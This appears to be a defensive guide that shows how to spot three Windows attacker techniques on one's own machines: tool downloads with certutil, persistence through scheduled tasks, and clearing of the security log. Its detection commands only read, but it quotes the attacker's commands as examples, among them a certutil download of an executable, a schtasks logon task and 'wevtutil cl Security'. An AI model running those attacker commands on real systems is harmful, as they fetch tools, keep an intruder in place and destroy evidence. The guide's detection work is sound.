# Windows tells on him

From the video "3 Windows commands hackers love. Each one tells on him." Free, by hand or with Claude (`SKILL.md` in this folder). Every check only reads. Only for your own computers.

Open PowerShell. For check 3, open it as administrator.

## Trick 1: Windows fetches his tools for him

The hacker: `certutil -urlcache -f http://... kit.exe`. Certutil is a normal Windows program for certificates, but it can also download files.

You: certutil keeps a list of the addresses.

```
certutil -urlcache
```

Most lines are normal: Windows downloads certificate lists all day. This hides the normal ones:

```
certutil -urlcache | Select-String 'https?://' | Where-Object { $_ -notmatch '\.(crl|crt|cer|p7b|p7c|stl|cab)|ocsp|pki' }
```

Look for an address that ends in `.exe`, `.dll`, `.zip`, `.txt`, or a bare number like `http://203.0.113.7/`.

Good to know: the list belongs to ONE user. Run it with the account you suspect. The files are in `C:\Users\NAME\AppData\LocalLow\Microsoft\CryptnetUrlCache`.

## Trick 2: he books a wake-up call

The hacker: `schtasks /create /sc onlogon /tn Updater /tr C:\Temp\kit.exe`. Every time somebody logs in, his program starts again.

You: read the list, without Microsoft's own tasks.

```
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' } | ForEach-Object {
  [pscustomobject]@{ Task = $_.TaskPath + $_.TaskName; Author = $_.Author; Runs = ($_.Actions | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -join '; ' }
} | Format-List
```

Browsers, printers and drivers have tasks here too. Ask questions when the program sits in `C:\Users\Public`, `Temp`, `AppData` or `ProgramData`, or when nobody knows the name.

## Trick 3: he burns the guest book

The hacker: `wevtutil cl Security`. The Windows security log is empty.

You: clearing the log writes a new line, event 1102, with the time and the account that did it.

```
Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 1102 } | Format-List TimeCreated, Message
```

"No events were found" is good news. For the other logs, the same trace is event 104:

```
Get-WinEvent -FilterHashtable @{ LogName = 'System'; Id = 104 } | Format-List TimeCreated, Message
```

## If you find something

1. Don't delete it and don't restart: you would lose the traces.
2. Write down the time, the name and the path. Take a picture of the screen.
3. Take the computer off the network, keep it running, and call the person responsible for security.

## What these checks can't do

- The account in event 1102 is the account he USED. It can be a stolen one.
- He can empty the certutil list too (`certutil -urlcache * delete`), and he can hide a task from the normal list. So send your logs to another machine, where he can't reach them.
- Nothing found does not mean nobody is there.

## Where it comes from

- Microsoft: [certutil](https://learn.microsoft.com/windows-server/administration/windows-commands/certutil), [schtasks](https://learn.microsoft.com/windows-server/administration/windows-commands/schtasks-create), [event 1102](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-1102)
- What certutil leaves behind: [Cyber Triage](https://www.cybertriage.com/dfir-next-steps/dfir-next-steps-what-to-do-after-you-find-a-suspicious-use-of-certutil-exe/)
- One real group, APT41, used all three: [MITRE ATT&CK G0096](https://attack.mitre.org/groups/G0096/) (T1105, T1053.005, T1685.005). Five people are on its [FBI wanted poster](https://www.fbi.gov/wanted/cyber/apt-41-group/apt-41-group-cyber-wanted-web.pdf).

Not affiliated with Anthropic or Microsoft.
